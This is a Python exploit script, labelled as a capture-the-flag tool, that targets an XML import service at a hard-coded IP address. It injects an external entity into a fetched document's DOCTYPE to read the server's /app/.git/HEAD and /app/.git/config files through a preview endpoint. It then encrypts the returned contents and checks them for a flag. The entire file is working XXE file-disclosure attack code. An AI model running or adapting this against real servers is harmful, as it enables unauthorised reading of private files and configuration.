#!/usr/bin/env python3
"""E-ALT-007: CTF only, encrypted read-only source-origin checks through known XXE.
Public data contains NO raw server response. Keep private key outside GitHub.
Exactly 1 GET published document + at most 2 PREVIEW POSTs, never commit/reconcile.
"""
import base64,hashlib,json,re,subprocess,tempfile,time,urllib.error,urllib.request
from pathlib import Path
BASE='http://89.108.127.99:8097'
DOCTYPE=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
NARRATIVE=b'<m:Narrative>&footer;</m:Narrative>'
PUB=Path(__file__).with_name('alt07_public.pem')
opener=urllib.request.build_opener(urllib.request.ProxyHandler({}))
def request(path,body=None):
    req=urllib.request.Request(BASE+path,data=body,method='POST' if body is not None else 'GET',
      headers={'User-Agent':'Meridian-CTF-ALT07/1.0','Accept':'application/json,application/xml',
               **({'Content-Type':'application/xml'} if body is not None else {})})
    try:
        with opener.open(req,timeout=12) as res:return res.status,res.read(25000)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(25000)
def seal(message):
    b=message.encode('utf8','replace')[:3000]
    out=[]
    for i in range(0,len(b),160):
        encrypted=subprocess.run(
          ['openssl','pkeyutl','-encrypt','-pubin','-inkey',str(PUB),
           '-pkeyopt','rsa_padding_mode:oaep','-pkeyopt','rsa_oaep_md:sha256'],
          input=b[i:i+160],capture_output=True,check=True)
        out.append(base64.b64encode(encrypted.stdout).decode())
    return out
def make(source,path):
    if source.count(DOCTYPE)!=1 or source.count(NARRATIVE)!=1 or len(source)>150_000:
        raise ValueError('Unexpected public XML')
    name='probe'
    doctype=DOCTYPE[:-1]+b' [<!ENTITY probe SYSTEM "'+path.encode()+b'">]>'
    return source.replace(DOCTYPE,doctype,1).replace(NARRATIVE,b'<m:Narrative>&probe;</m:Narrative>',1)
def main():
    status,original=request('/api/documents/CLR-2610-071.xml')
    print('Public XML source HTTP',status,'bytes',len(original))
    if status!=200:return
    targets=[('git_head','/app/.git/HEAD'),('git_config','/app/.git/config')]
    for label,local_file in targets:
        time.sleep(2.4)
        code,raw=request('/api/imports/preview',make(original,local_file))
        try:o=json.loads(raw)
        except ValueError:o={}
        narrative=o.get('narrative','') if isinstance(o,dict) else ''
        detail=o.get('detail','') if isinstance(o,dict) else ''
        if not isinstance(narrative,str):narrative=''
        if not isinstance(detail,str):detail=''
        report={'label':label,'http':code,
                'narrative_bytes':len(narrative.encode()),'narrative_sha256':hashlib.sha256(narrative.encode()).hexdigest(),
                'detail_bytes':len(detail.encode()),'has_possible_flag':bool(re.search(r'CTF365\{[^}]+\}',narrative+detail)),
                'enc_narrative':seal(narrative),'enc_detail':seal(detail)}
        print('ALT07_PRIVATE_ENCRYPTED',json.dumps(report,ensure_ascii=True))
        if code==429:break
if __name__=='__main__':main()
